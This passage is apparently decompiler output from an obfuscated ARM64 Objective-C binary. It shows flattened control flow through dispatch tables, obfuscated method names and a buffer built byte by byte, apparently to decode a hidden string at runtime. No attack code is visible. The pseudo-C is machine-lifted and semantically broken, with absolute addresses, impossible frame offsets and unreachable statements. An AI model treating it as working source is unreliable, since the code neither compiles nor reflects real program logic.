    id r_27a8 = objc_msgSend(*(uint32_t *)(0x75 + 0x14c), t_2718);  /* 0x1013d27a8 */
    *(uint64_t *)(frame + 0x2e8) = *(uint64_t *)(t_23f4 + 0xb0);  /* 0x1013d27c0 */
    *(uint64_t *)(frame + 0x2f0) = *(uint64_t *)(t_23f4 + 0x128);  /* 0x1013d27c0 */
    *(uint64_t *)(frame + 0x2d8) = *(uint32_t *)(t_23f4 + 0xa0);  /* 0x1013d27c4 */
    *(uint64_t *)(frame + 0x2c8) = *(uint32_t *)(t_23f4 + 0xa0);  /* 0x1013d27c8 */
    *(uint64_t *)(frame + 0x2b8) = *(uint32_t *)(t_23f4 + 0xa0);  /* 0x1013d27cc */
    id r_27e4 = objc_msgSend(*(uint32_t *)(0x75 + 0x14c), t_2718);  /* 0x1013d27e4 */
    *(uint64_t *)(frame + 0x2e8) = *(uint64_t *)(t_23f4 + 0xf0);  /* 0x1013d27fc */
    *(uint64_t *)(frame + 0x2f0) = *(uint64_t *)(t_23f4 + 0x128);  /* 0x1013d27fc */
    *(uint64_t *)(frame + 0x2d8) = *(uint32_t *)(t_23f4 + 0xe0);  /* 0x1013d2800 */
    *(uint64_t *)(frame + 0x2c8) = *(uint32_t *)(t_23f4 + 0xe0);  /* 0x1013d2804 */
    *(uint64_t *)(frame + 0x2b8) = *(uint32_t *)(t_23f4 + 0xe0);  /* 0x1013d2808 */
    id r_2820 = objc_msgSend(*(uint32_t *)(0x75 + 0x14c), t_2718);  /* 0x1013d2820 */
    *(uint64_t *)(frame + 0x2d8) = *(uint64_t *)(t_23f4 + 0x120);  /* 0x1013d2834 */
    *(uint64_t *)(frame + 0x2c8) = *(uint32_t *)(t_23f4 + 0x100);  /* 0x1013d2838 */
    *(uint64_t *)(frame + 0x2b8) = *(uint32_t *)(t_23f4 + 0x100);  /* 0x1013d283c */
    id r_2854 = objc_msgSend(*(uint32_t *)(0x75 + 0x14c), t_2718);  /* 0x1013d2854 */
    *(uint64_t *)(frame + 0x21c) = ((*(uint32_t *)(0x75 + 0x14c)) + (*(uint32_t *)(0x75 + 0x14c)) | 0xff000000 + 0x1 == 0x0 ? 1 : 0);  /* 0x1013d2860 */
    uint64_t v8_2868 = dispatch_table_101fa2ae0[((*(uint32_t *)(0x75 + 0x14c)) + (*(uint32_t *)(0x75 + 0x14c)) | 0xff000000 + 0x1 == 0x0 ? 1 : 0)];  /* 0x1013d2868 */
    goto *(v8_2868);  /* unresolved indirect jump */  /* 0x1013d2870 */
    uint64_t t_2878 = sub_101418eec((*(uint32_t *)(0x75 + 0x14c)) + (*(uint32_t *)(0x75 + 0x14c)) | 0xff000000 + 0x1, t_2718, *(uint32_t *)(t_23f4 + 0x100) + 0x101fa1000, 0x0, 0xb1, 0x6e);  /* 0x1013d2878 */
    *(uint64_t *)(frame + 0x20c) = (t_2878 == (*(uint32_t *)(t_23f4 + 0x100)) ? 1 : 0);  /* 0x1013d2888 */
    if ((t_2878 == (*(uint32_t *)(t_23f4 + 0x100)) ) goto L_1013bcce8;  /* 0x1013d2898 */
    goto L_1013bcce0;  /* 0x1013d2898 */
    uint64_t t_28a0 = sub_1013e5c94(t_2878 + (*(uint32_t *)(t_23f4 + 0x100)), t_2718, *(uint32_t *)(t_23f4 + 0x100) + 0x101fa1000, 0x0, 0xb1, 0x6e);  /* 0x1013d28a0 */
    goto L_1013d290c;  /* 0x1013d28b4 */
L_1013d28b8:;
    _objc_release(*(uint32_t *)(0x75 + 0x14c));  /* 0x1013d28bc */
    uint64_t t_28d4 = sub_1013bbf58(t_2688, t_2718, *(uint32_t *)(t_23f4 + 0x100) + 0x101fa1000, 0x0, 0xb1, 0x6e);  /* 0x1013d28d4 */
    *(uint64_t *)(frame + 0x2b8) = (t_2688 != qT5mR8vD2n ? 1 : 0);  /* 0x1013d28dc */
    *(uint64_t *)(frame + 0x2c0) = t_28d4;  /* 0x1013d28dc */
    id r_28f8 = objc_msgSend(*(uint32_t *)(0x75 + 0x14c), t_2878);  /* 0x1013d28f8 */
    goto L_1013d2ab8;  /* 0x1013d2900 */
L_1013d2904:;
L_1013d290c:;
    uint64_t v9_292c = (*(uint32_t *)(0x75 + 0x14c)) + (*(uint32_t *)(0x75 + 0x14c)) | 0xff000000 + 0x1 - 0x9b704f33bfba0000 + 0x9b704f33bfba0000;  /* 0x1013d292c */
    uint64_t t_2934 = sub_1013e5cc4(v9_292c + (*(uint32_t *)(*(uint32_t *)(t_23f4 + 0x100) + 0x1020f8000)), t_2878, *(uint32_t *)(t_23f4 + 0x100) + 0x101fa1000, 0x0, 0xb1, 0x6e);  /* 0x1013d2934 */
    *(uint64_t *)(frame + 0x168) = t_2934;  /* 0x1013d2938 */
    uint64_t v0_2948 = (*(uint32_t *)(*(uint32_t *)(t_23f4 + 0x100) + 0x1020f8000)) + (*(uint32_t *)(0x75 + 0x14c)) + (*(uint32_t *)(0x75 + 0x14c)) | 0xff000000 + 0x1;  /* 0x1013d2948 */
    uint64_t t_294c = sub_1013e5cc4(v0_2948, t_2878, *(uint32_t *)(t_23f4 + 0x100) + 0x101fa1000, 0x0, 0xb1, 0x6e);  /* 0x1013d294c */
    *(uint64_t *)(frame + 0x148) = t_294c;  /* 0x1013d2950 */
    uint64_t v0_2960 = (*(uint32_t *)(*(uint32_t *)(t_23f4 + 0x100) + 0x1020f8000)) + (*(uint32_t *)(0x75 + 0x14c)) + (*(uint32_t *)(0x75 + 0x14c)) | 0xff000000 + 0x1;  /* 0x1013d2960 */
    uint64_t t_2964 = sub_1013e5c94(v0_2960, t_2878, *(uint32_t *)(t_23f4 + 0x100) + 0x101fa1000, 0x0, 0xb1, 0x6e);  /* 0x1013d2964 */
    uint64_t v10_2974 = (*(uint32_t *)(0x75 + 0x14c)) + (*(uint32_t *)(0x75 + 0x14c)) | 0xff000000 + 0x1 + (*(uint32_t *)(t_23f4 + 0x100)) & (*(uint32_t *)(*(uint32_t *)(t_23f4 + 0x100) + 0x1020f8000));  /* 0x1013d2974 */
    uint64_t v8_2978 = (*(uint32_t *)(0x75 + 0x14c)) + (*(uint32_t *)(0x75 + 0x14c)) | 0xff000000 + 0x1 + (*(uint32_t *)(t_23f4 + 0x100)) | (*(uint32_t *)(*(uint32_t *)(t_23f4 + 0x100) + 0x1020f8000));  /* 0x1013d2978 */
    uint64_t t_2980 = sub_1013e5c94(v10_2974 + v8_2978, t_2878, *(uint32_t *)(t_23f4 + 0x100) + 0x101fa1000, 0x0, 0xb1, 0x6e);  /* 0x1013d2980 */
    uint64_t t_298c = sub_101418fa4((*(uint32_t *)(0x75 + 0x14c)) + (*(uint32_t *)(0x75 + 0x14c)) | 0xff000000 + 0x1, t_2878, *(uint32_t *)(t_23f4 + 0x100) + 0x101fa1000, 0x0, 0xb1, 0x6e);  /* 0x1013d298c */
    uint64_t t_2998 = sub_101418fcc((*(uint32_t *)(0x75 + 0x14c)) + (*(uint32_t *)(0x75 + 0x14c)) | 0xff000000 + 0x1, t_2878, *(uint32_t *)(t_23f4 + 0x100) + 0x101fa1000, 0x0, 0xb1, 0x6e);  /* 0x1013d2998 */
    uint64_t t_29a4 = sub_101418fb8((*(uint32_t *)(0x75 + 0x14c)) + (*(uint32_t *)(0x75 + 0x14c)) | 0xff000000 + 0x1, t_2878, *(uint32_t *)(t_23f4 + 0x100) + 0x101fa1000, 0x0, 0xb1, 0x6e);  /* 0x1013d29a4 */
    *(uint64_t *)(frame + 0x2e8) = t_29a4;  /* 0x1013d29b0 */
    *(uint64_t *)(frame + 0x2f0) = t_2878;  /* 0x1013d29b0 */
    *(uint64_t *)(frame + 0x2c0) = *(uint64_t *)(frame + 0xe8);  /* 0x1013d29c8 */
    *(uint64_t *)(frame + 0x2b0) = *(uint32_t *)(t_23f4 + 0x100) + 0x101fa0000;  /* 0x1013d29d8 */
    *(uint64_t *)(frame + 0x2b8) = *(uint64_t *)(frame + 0x108);  /* 0x1013d29d8 */
    id r_29e8 = objc_msgSend(*(uint32_t *)(0x75 + 0x14c), t_2878);  /* 0x1013d29e8 */
    *(uint64_t *)(frame + 0x1ec) = ((*(uint32_t *)(t_23f4 + 0x100)) == (*(uint32_t *)(t_23f4 + 0x100)) ? 1 : 0);  /* 0x1013d29f8 */
    if (((*(uint32_t *)(t_23f4 + 0x100)) == (*(uint32_t *)(t_23f4 + 0x100)) ) goto L_1013d28b8;  /* 0x1013d2a08 */
    goto L_1013d2874;  /* 0x1013d2a08 */
    uint64_t t_2a10 = sub_1013e5c94(*(uint32_t *)(t_23f4 + 0x100), t_2878, *(uint32_t *)(t_23f4 + 0x100) + 0x101fa1000, 0x0, 0xb1, 0x6e);  /* 0x1013d2a10 */
    uint64_t t_2a1c = sub_1013e5cc4((*(uint32_t *)(t_23f4 + 0x100)) + (*(uint32_t *)(t_23f4 + 0x100)), t_2878, *(uint32_t *)(t_23f4 + 0x100) + 0x101fa1000, 0x0, 0xb1, 0x6e);  /* 0x1013d2a1c */
    uint64_t t_2a28 = sub_1013e5cc4((*(uint32_t *)(t_23f4 + 0x100)) + (*(uint32_t *)(t_23f4 + 0x100)), t_2878, *(uint32_t *)(t_23f4 + 0x100) + 0x101fa1000, 0x0, 0xb1, 0x6e);  /* 0x1013d2a28 */
    *(uint64_t *)(frame + 0x2c8) = t_2a28;  /* 0x1013d2a34 */
    *(uint64_t *)(frame + 0x2d0) = firstPortAddr;  /* 0x1013d2a34 */
    id r_2a50 = objc_msgSend(*(uint32_t *)(0x75 + 0x14c), t_2878);  /* 0x1013d2a50 */
    _objc_release(*(uint32_t *)(0x75 + 0x14c));  /* 0x1013d2a5c */
    uint64_t t_2a78 = sub_1013bbf58(t_2a10, t_2878, *(uint32_t *)(t_23f4 + 0x100) + 0x101fa1000, 0x0, 0xb1, 0x6e);  /* 0x1013d2a78 */
    *(uint64_t *)(frame + 0x2b8) = (t_2a10 != qT5mR8vD2n ? 1 : 0);  /* 0x1013d2a80 */
    *(uint64_t *)(frame + 0x2c0) = t_2a78;  /* 0x1013d2a80 */
    id r_2a98 = objc_msgSend(*(uint32_t *)(0x75 + 0x14c), t_2878);  /* 0x1013d2a98 */
    uint64_t t_2aa8 = sub_1013d2ae8(t_2a10, t_2878, *(uint32_t *)(t_23f4 + 0x100) + 0x101fa1000, 0x0, 0xb1, 0x6e);  /* 0x1013d2aa8 */
    uint64_t t_2ab0 = sub_1013e0f30(t_2a10, t_2878, *(uint32_t *)(t_23f4 + 0x100) + 0x101fa1000, 0x0, 0xb1, 0x6e);  /* 0x1013d2ab0 */
L_1013d2ab8:;
    uint64_t t_2ac0 = sub_10100cb8c(t_298c, t_2980, *(uint32_t *)(t_23f4 + 0x100) + 0x101fa1000, 0x0, 0xb1, 0x6e);  /* 0x1013d2ac0 */
    id r_2adc = objc_msgSend(*(uint32_t *)(0x75 + 0x14c), t_2878);  /* 0x1013d2adc */
    goto L_1013d261c;  /* 0x1013d2ae4 */
}

- (BOOL)cK7xN3pH9w:(const char *)cK7xN3pH9w result:(id)result
{
    uint8_t frame[0x6f0];
    uint64_t r_6b78;
    uint64_t r_6bac;
    uint64_t r_6bf4;
    uint64_t r_6c10;
    uint64_t r_6c38;
    uint64_t r_6cb4;
    uint64_t r_6cd0;
    uint64_t r_6cf8;
    uint64_t r_6d6c;
    uint64_t r_6d88;
    uint64_t r_6db0;
    uint64_t r_6e8c;
    uint64_t r_6f50;
    uint64_t r_7004;
    uint64_t r_7020;
    uint64_t r_704c;
    uint64_t r_70c0;
    uint64_t r_70dc;
    uint64_t r_7104;
    uint64_t t_6780;
    uint64_t t_67bc;
    uint64_t t_67f0;
    uint64_t t_6824;
    uint64_t t_6844;
    uint64_t t_6910;
    uint64_t t_696c;
    uint64_t t_6990;
    uint64_t t_69bc;
    uint64_t t_6a54;
    uint64_t t_6a88;
    uint64_t t_6ab4;
    uint64_t t_6bdc;
    uint64_t t_6be4;
    uint64_t t_6bfc;
    uint64_t t_6c18;
    uint64_t t_6c9c;
    uint64_t t_6ca4;
    uint64_t t_6cbc;
    uint64_t t_6cd8;
    uint64_t t_6d54;
    uint64_t t_6d5c;
    uint64_t t_6d74;
    uint64_t t_6d90;
    uint64_t t_6e70;
    uint64_t t_6f60;
    uint64_t t_6f6c;
    uint64_t t_6f78;
    uint64_t t_6fec;
    uint64_t t_6ff4;
    uint64_t t_700c;
    uint64_t t_7028;
    uint64_t t_70a8;
    uint64_t t_70b0;
    uint64_t t_70c8;
    uint64_t t_70e4;
    uint64_t t_7150;
    uint64_t t_715c;
    uint64_t t_7168;
    uint64_t v0_6968;
    uint64_t v11_6b50;
    uint64_t v21_6b1c;
    uint64_t v9_692c;
    uint64_t v9_6df0;
L_1013d2bb8:;
    *(uint64_t *)(frame + 0xc1fffd58) = cK7xN3pH9w;  /* 0x1013d2be4 */
    *(uint64_t *)(frame + 0xc1fffd68) = self;  /* 0x1013d2be8 */
    *(uint64_t *)(frame + 0xc1ffffa0) = *(uint64_t *)(*(uint64_t *)(0x101930000 + 0xeb8));  /* 0x1013d2bf8 */
    *(uint64_t *)(frame + 0xc1ffff98) = 0x101fa59c0;  /* 0x1013d2c08 */
    *(uint64_t *)(frame + 0xc1ffff94) = ((*(uint32_t *)(0x102083f60)) == 0x0 ? 1 : 0);  /* 0x1013d2c30 */
    *(uint64_t *)(frame + 0xc1ffff88) = 0x101fa2ae0;  /* 0x1013d2c34 */
    *(uint64_t *)(frame + 0xc1ffff84) = 0x1fe;  /* 0x1013d2c3c */
    *(uint64_t *)(frame + 0xc1ffff78) = 0x101fa59d0;  /* 0x1013d2c48 */
    *(uint64_t *)(frame + 0xc1ffff68) = 0x101fa59e0;  /* 0x1013d2c54 */
    *(uint64_t *)(frame + 0xc1ffff58) = 0x101fa59f0;  /* 0x1013d2c60 */
    *(uint64_t *)(frame + 0xc1ffff48) = 0x101fa2ae0;  /* 0x1013d2c64 */
    *(uint64_t *)(frame + 0xc1ffff44) = 0x202;  /* 0x1013d2c6c */
    *(uint64_t *)(frame + 0xc1ffff38) = 0x101fa5a00;  /* 0x1013d2c78 */
    *(uint64_t *)(frame + 0xc1ffff28) = 0x101fa5a10;  /* 0x1013d2c84 */
    *(uint64_t *)(frame + 0xc1ffff18) = 0x101fa5a20;  /* 0x1013d2c90 */
    *(uint64_t *)(frame + 0xc1ffff08) = 0x101fa2ae0;  /* 0x1013d2c94 */
    *(uint64_t *)(frame + 0xc1ffff04) = 0x218;  /* 0x1013d2c9c */
    *(uint64_t *)(frame + 0xc1fffef8) = 0x101fa5a30;  /* 0x1013d2ca8 */
    *(uint64_t *)(frame + 0xc1fffee8) = 0x101fa2ae0;  /* 0x1013d2cac */
    *(uint64_t *)(frame + 0xc1fffee4) = 0x204;  /* 0x1013d2cb4 */
    *(uint64_t *)(frame + 0xc1fffed8) = 0x101fa2ae0;  /* 0x1013d2cb8 */
    *(uint64_t *)(frame + 0xc1fffed4) = 0x23e;  /* 0x1013d2cc0 */
    *(uint64_t *)(frame + 0xc1fffec8) = 0x101fa5a40;  /* 0x1013d2ccc */
    *(uint64_t *)(frame + 0xc1fffeb8) = 0x101fa2ae0;  /* 0x1013d2cd0 */
    *(uint64_t *)(frame + 0xc1fffeb4) = 0x207;  /* 0x1013d2cd8 */
    *(uint64_t *)(frame + 0xc1fffea8) = 0x101fa2ae0;  /* 0x1013d2cdc */
    *(uint64_t *)(frame + 0xc1fffea4) = 0x23e;  /* 0x1013d2ce0 */
    *(uint64_t *)(frame + 0xc1fffe98) = 0x101fa5a50;  /* 0x1013d2cec */
    *(uint64_t *)(frame + 0xc1fffe88) = 0x101fa2ae0;  /* 0x1013d2cf0 */
    *(uint64_t *)(frame + 0xc1fffe84) = 0x219;  /* 0x1013d2cf8 */
    *(uint64_t *)(frame + 0xc1fffe78) = 0x101fa5a60;  /* 0x1013d2d04 */
    *(uint64_t *)(frame + 0xc1fffe68) = 0x101fa2ae0;  /* 0x1013d2d08 */
    *(uint64_t *)(frame + 0xc1fffe64) = 0x225;  /* 0x1013d2d10 */
    *(uint64_t *)(frame + 0xc1fffe58) = 0x101fa2ae0;  /* 0x1013d2d14 */
    *(uint64_t *)(frame + 0xc1fffe54) = 0x219;  /* 0x1013d2d18 */
    *(uint64_t *)(frame + 0xc1fffe48) = 0x101fa2ae0;  /* 0x1013d2d1c */
    *(uint64_t *)(frame + 0xc1fffe44) = 0x23e;  /* 0x1013d2d20 */
    *(uint64_t *)(frame + 0xc1fffe38) = 0x101fa5a70;  /* 0x1013d2d2c */
    *(uint64_t *)(frame + 0xc1fffe28) = 0x101fa2ae0;  /* 0x1013d2d30 */
    *(uint64_t *)(frame + 0xc1fffe24) = 0x226;  /* 0x1013d2d38 */
    *(uint64_t *)(frame + 0xc1fffe18) = 0x101fa2ae0;  /* 0x1013d2d3c */
    *(uint64_t *)(frame + 0xc1fffe14) = 0x226;  /* 0x1013d2d40 */
    *(uint64_t *)(frame + 0xc1fffe08) = 0x101fa2ae0;  /* 0x1013d2d44 */
    *(uint64_t *)(frame + 0xc1fffe04) = 0x23e;  /* 0x1013d2d48 */
    *(uint64_t *)(frame + 0xc1fffdf8) = 0x101fa2ae0;  /* 0x1013d2d4c */
    *(uint64_t *)(frame + 0xc1fffdf4) = 0x23e;  /* 0x1013d2d50 */
    *(uint64_t *)(frame + 0xc1fffde8) = 0x101fa2ae0;  /* 0x1013d2d54 */
    *(uint64_t *)(frame + 0xc1fffde4) = 0x23e;  /* 0x1013d2d58 */
    *(uint64_t *)(frame + 0xc1fffdd8) = 0x101fa5a80;  /* 0x1013d2d64 */
    *(uint64_t *)(frame + 0xc1fffdc8) = 0x101fa5a90;  /* 0x1013d2d70 */
    *(uint64_t *)(frame + 0xc1fffdb8) = 0x101fa5aa0;  /* 0x1013d2d7c */
    *(uint64_t *)(frame + 0xc1fffda8) = 0x101fa2ae0;  /* 0x1013d2d80 */
    *(uint64_t *)(frame + 0xc1fffda4) = 0x23c;  /* 0x1013d2d88 */
    *(uint64_t *)(frame + 0xc1fffd98) = 0x101fa5ab0;  /* 0x1013d2d94 */
    *(uint64_t *)(frame + 0xc1fffd88) = 0x101fa2ae0;  /* 0x1013d2d98 */
    *(uint64_t *)(frame + 0xc1fffd84) = 0x23c;  /* 0x1013d2d9c */
    *(uint64_t *)(frame + 0xc1fffd78) = 0x101fa2ae0;  /* 0x1013d2da0 */
    *(uint64_t *)(frame + 0xc1fffd74) = 0x23e;  /* 0x1013d2da4 */
    *(uint64_t *)(frame + 0xc1fffd60) = result;  /* 0x1013d2da8 */
    if (((*(uint32_t *)(0x102083f60)) == 0x0 ) goto L_1013d2db4;  /* 0x1013d2db0 */
    goto L_1013d6724;  /* 0x1013d2db0 */
    *(uint8_t *)(0x101fa1ee0) = 0xffffff70;  /* 0x1013d2dcc */
    *(uint8_t *)(0x101fa1ee0 + 0x1) = (0x52 & ~ 0x20) | 0x20;  /* 0x1013d2dec */
    *(uint8_t *)(0x101fa1ee0 + 0x2) = 0x65;  /* 0x1013d2df8 */
    *(uint8_t *)(0x101fa1ee0 + 0x3) = 0x66;  /* 0x1013d2e0c */
    *(uint8_t *)(0x101fa1ee0 + 0x4) = 0x6c;  /* 0x1013d2e1c */
    *(uint8_t *)(0x101fa1ee0 + 0x5) = 0x6d;  /* 0x1013d2e30 */
    *(uint8_t *)(0x101fa1ee0 + 0x6) = 0x67;  /* 0x1013d2e3c */
    *(uint8_t *)(0x101fa1ee0 + 0x7) = 0x7b;  /* 0x1013d2e54 */
    *(uint8_t *)(0x101fa1ee0 + 0x8) = 0x7d;  /* 0x1013d2e70 */
    *(uint8_t *)(0x101fa1ee0 + 0x9) = 0xffffff3a;  /* 0x1013d2e7c */
    *(uint8_t *)(0x101fa1ee0 + 0xa) = 0xc7 | (0x18 & ~ 0xc7);  /* 0x1013d2e98 */
    *(uint8_t *)(0x101fa1ee0 + 0xb) = 0x70;  /* 0x1013d2ea4 */
    *(uint8_t *)(0x101fa1ee0 + 0xc) = 0xff & (0x8d | ~ 0xff);  /* 0x1013d2ec4 */
    *(uint8_t *)(0x101fa1ee0 + 0xd) = 0x6f;  /* 0x1013d2ed8 */
    *(uint8_t *)(0x101fa1ee0 + 0xe) = 0x6f;  /* 0x1013d2eec */
    *(uint8_t *)(0x101fa1ee0 + 0xf) = 0x65;  /* 0x1013d2f00 */
    *(uint8_t *)(0x101fa1ee0 + 0x10) = 0x7f;  /* 0x1013d2f14 */
    *(uint8_t *)(0x101fa1ee0 + 0x11) = 0xffffffffffffffff;  /* 0x1013d2f28 */
    *(uint8_t *)(0x101fa1ee0 + 0x12) = 0x7d;  /* 0x1013d2f3c */
    *(uint8_t *)(0x101fa1ee0 + 0x13) = (0xac & ~ 0x89) | 0x1;  /* 0x1013d2f5c */
    *(uint8_t *)(0x101fa1ee0 + 0x14) = (0xb1 & ~ 0xc2) | 0x42;  /* 0x1013d2f78 */
    *(uint8_t *)(0x101fa1ee0 + 0x15) = 0x20;  /* 0x1013d2f88 */
    *(uint8_t *)(0x101fa1ee0 + 0x16) = 0x76;  /* 0x1013d2fa0 */
    *(uint8_t *)(0x101fa1ee0 + 0x17) = 0x72;  /* 0x1013d2fb4 */
    *(uint8_t *)(0x101fa1ee0 + 0x18) = 0x6f;  /* 0x1013d2fc8 */
    *(uint8_t *)(0x101fa1ee0 + 0x19) = (0x50 & ~ 0x33) | 0x23;  /* 0x1013d2fe8 */
    *(uint8_t *)(0x101fa1ee0 + 0x1a) = 0x3d;  /* 0x1013d2ff8 */
    *(uint8_t *)(0x101fa1ee0 + 0x1b) = 0x30;  /* 0x1013d300c */
    *(uint8_t *)(0x101fa1ee0 + 0x1c) = 0x78;  /* 0x1013d301c */
    *(uint8_t *)(0x101fa1ee0 + 0x1d) = 0xffffff25;  /* 0x1013d3028 */
    *(uint8_t *)(0x101fa1ee0 + 0x1e) = 0x6c;  /* 0x1013d3034 */
    *(uint8_t *)(0x101fa1ee0 + 0x1f) = 0x6c;  /* 0x1013d3044 */
    *(uint8_t *)(0x101fa1ee0 + 0x20) = (0x21 & ~ 0xe9) | 0xc8 ^ 0xb0;  /* 0x1013d3068 */
    *(uint8_t *)(0x101fa1ee0 + 0x21) = 0xdf & (0xae | ~ 0x8e);  /* 0x1013d3088 */
    *(uint8_t *)(0x101fa1ee0 + 0x22) = 0x74;  /* 0x1013d3098 */
    *(uint8_t *)(0x101fa1ee0 + 0x23) = 0x71;  /* 0x1013d30b0 */
    *(uint8_t *)(0x101fa1ee0 + 0x24) = 0x73;  /* 0x1013d30bc */
    *(uint8_t *)(0x101fa1ee0 + 0x25) = 0x6b;  /* 0x1013d30c8 */
    *(uint8_t *)(0x101fa1ee0 + 0x26) = 0x7f;  /* 0x1013d30e4 */
    *(uint8_t *)(0x101fa1ee0 + 0x27) = 0x30;  /* 0x1013d30f4 */
    *(uint8_t *)(0x101fa1ee0 + 0x28) = (0xf5 & ~ 0x8d) | 0x8;  /* 0x1013d3110 */
    *(uint8_t *)(0x101fa1ee0 + 0x29) = 0x25;  /* 0x1013d312c */
    *(uint8_t *)(0x101fa1ee0 + 0x2a) = 0x7e;  /* 0x1013d3148 */
    *(uint8_t *)(0x101fa1ee0 + 0x2b) = 0x6c;  /* 0x1013d3158 */
    *(uint8_t *)(0x101fa1ee0 + 0x2c) = 0x78;  /* 0x1013d316c */
    *(uint8_t *)(0x101fa1ee0 + 0x2d) = 0x20;  /* 0x1013d3180 */
    *(uint8_t *)(0x101fa1ee0 + 0x2e) = 0x76;  /* 0x1013d3194 */
    *(uint8_t *)(0x101fa1ee0 + 0x2f) = 0xffffff6d;  /* 0x1013d31a0 */
    *(uint8_t *)(0x101fa1ee0 + 0x30) = 0x6d;  /* 0x1013d31ac */
    *(uint8_t *)(0x101fa1ee0 + 0x31) = 0x61;  /* 0x1013d31c0 */
    *(uint8_t *)(0x101fa1ee0 + 0x32) = 0x81;  /* 0x1013d31e0 */
    *(uint8_t *)(0x101fa1ee0 + 0x33) = 0x3f;  /* 0x1013d31f4 */
    *(uint8_t *)(0x101fa1ee0 + 0x34) = 0x70;  /* 0x1013d3208 */
    *(uint8_t *)(0x101fa1ee0 + 0x35) = (0x2b & ~ 0x26) | 0x4 ^ 0x75;  /* 0x1013d3228 */
    *(uint8_t *)(0x101fa1ee0 + 0x36) = 0x25;  /* 0x1013d3238 */
    *(uint8_t *)(0x101fa1ee0 + 0x37) = 0x6c;  /* 0x1013d3248 */
    *(uint8_t *)(0x101fa1ee0 + 0x38) = 0x6c;  /* 0x1013d325c */
    *(uint8_t *)(0x101fa1ee0 + 0x39) = 0x9b;  /* 0x1013d327c */
    *(uint8_t *)(0x101fa1ee0 + 0x3a) = 0x46;  /* 0x1013d3294 */
    *(uint8_t *)(0x101fa1ee0 + 0x3b) = 0x6c;  /* 0x1013d32a8 */
    *(uint8_t *)(0x101fa1ee0 + 0x3c) = (0x68 & ~ 0x7) | 0x7;  /* 0x1013d32c4 */
    *(uint8_t *)(0x101fa1ee0 + 0x3d) = 0x63;  /* 0x1013d32d4 */
    *(uint8_t *)(0x101fa1ee0 + 0x3e) = 0x61;  /* 0x1013d32e0 */
    *(uint8_t *)(0x101fa1ee0 + 0x3f) = 0xffffff6c;  /* 0x1013d32ec */
    *(uint8_t *)(0x101fa1ee0 + 0x40) = 0xffffff5f;  /* 0x1013d32f8 */
    *(uint8_t *)(0x101fa1ee0 + 0x41) = 0x67;  /* 0x1013d3308 */
    *(uint8_t *)(0x101fa1ee0 + 0x42) = 0x61;  /* 0x1013d3314 */
    *(uint8_t *)(0x101fa1ee0 + 0x43) = (0x52 & ~ 0xda) | 0x88 ^ 0xec;  /* 0x1013d3338 */
    /* 0x1013d3348: bfxil w14, w9, #0, #3 */
    *(uint8_t *)(0x101fa1ee0 + 0x44) = 0xf8 & ~ 0x60;  /* 0x1013d3350 */
    *(uint8_t *)(0x101fa1ee0 + 0x45) = 0x7a;  /* 0x1013d3368 */
    *(uint8_t *)(0x101fa1ee0 + 0x46) = 0x74;  /* 0x1013d337c */
    *(uint8_t *)(0x101fa1ee0 + 0x47) = 0x3f;  /* 0x1013d3390 */
    *(uint8_t *)(0x101fa1ee0 + 0x48) = 0xdf & (0xad | ~ 0x9d);  /* 0x1013d33a8 */
    *(uint8_t *)(0x101fa1ee0 + 0x49) = 0x78;  /* 0x1013d33b4 */
    *(uint8_t *)(0x101fa1ee0 + 0x4a) = 0x77;  /* 0x1013d33c8 */
    *(uint8_t *)(0x101fa1ee0 + 0x4b) = 0x6c;  /* 0x1013d33d4 */
    *(uint8_t *)(0x101fa1ee0 + 0x4c) = 0x6c;  /* 0x1013d33e4 */
    *(uint8_t *)(0x101fa1ee0 + 0x4d) = (0x24 & ~ 0x5c) | 0x58;  /* 0x1013d3404 */
    *(uint8_t *)(0x101fa1ee0 + 0x4e) = 0xffffff20;  /* 0x1013d3410 */
    *(uint8_t *)(0x101fa1ee0 + 0x4f) = (0xb6 & ~ 0xc4) | 0x40;  /* 0x1013d342c */
    *(uint8_t *)(0x101fa1ee0 + 0x50) = 0x1a | (0xc5 & ~ 0x5f);  /* 0x1013d3450 */
    *(uint8_t *)(0x101fa1ee0 + 0x51) = 0x88888861;  /* 0x1013d345c */
    *(uint8_t *)(0x101fa1ee0 + 0x52) = 0xe5;  /* 0x1013d3474 */
    *(uint8_t *)(0x101fa1ee0 + 0x53) = 0xaaaaaa5f;  /* 0x1013d3480 */
    *(uint8_t *)(0x101fa1ee0 + 0x54) = 0x7f;  /* 0x1013d3498 */
    *(uint8_t *)(0x101fa1ee0 + 0x55) = (0x8a | ~ 0x1e) & 0x7f;  /* 0x1013d34ac */
    /* 0x1013d34bc: bfxil w16, w9, #0, #2 */
    *(uint8_t *)(0x101fa1ee0 + 0x56) = (0xfc & ~ 0x19) ^ 0xd8;  /* 0x1013d34c4 */
    *(uint8_t *)(0x101fa1ee0 + 0x57) = (0xb2 & ~ 0x97) | 0x5;  /* 0x1013d34e0 */
    *(uint8_t *)(0x101fa1ee0 + 0x58) = 0xa3;  /* 0x1013d34f8 */
    *(uint8_t *)(0x101fa1ee0 + 0x59) = 0x6a;  /* 0x1013d3514 */
    *(uint8_t *)(0x101fa1ee0 + 0x5a) = 0xf6 & (0x89 | ~ 0xe4);  /* 0x1013d3534 */
    *(uint8_t *)(0x101fa1ee0 + 0x5b) = 0x61;  /* 0x1013d3544 */
    *(uint8_t *)(0x101fa1ee0 + 0x5c) = 0x74;  /* 0x1013d3550 */
    *(uint8_t *)(0x101fa1ee0 + 0x5d) = (0x5b & ~ 0x38) | 0x20;  /* 0x1013d356c */
    *(uint8_t *)(0x101fa1ee0 + 0x5e) = 0xc2;  /* 0x1013d358c */
    *(uint8_t *)(0x101fa1ee0 + 0x5f) = 0x3d;  /* 0x1013d3598 */
    *(uint8_t *)(0x101fa1ee0 + 0x60) = 0xc8 | (0x17 & ~ 0xcd);  /* 0x1013d35bc */
    *(uint8_t *)(0x101fa1ee0 + 0x61) = 0x64;  /* 0x1013d35d4 */
    *(uint8_t *)(0x101fa1ee0 + 0x62) = 0x20;  /* 0x1013d35e4 */
    *(uint8_t *)(0x101fa1ee0 + 0x63) = 0x62;  /* 0x1013d35f0 */
    *(uint8_t *)(0x101fa1ee0 + 0x64) = 0x79;  /* 0x1013d35fc */
    *(uint8_t *)(0x101fa1ee0 + 0x65) = (0xda & ~ 0xae) | 0x24;  /* 0x1013d3618 */
    *(uint8_t *)(0x101fa1ee0 + 0x66) = (0x78 & ~ 0x1d) | 0x5;  /* 0x1013d3630 */
    *(uint8_t *)(0x101fa1ee0 + 0x67) = 0x7b;  /* 0x1013d3644 */
    *(uint8_t *)(0x101fa1ee0 + 0x68) = 0x3d;  /* 0x1013d3654 */
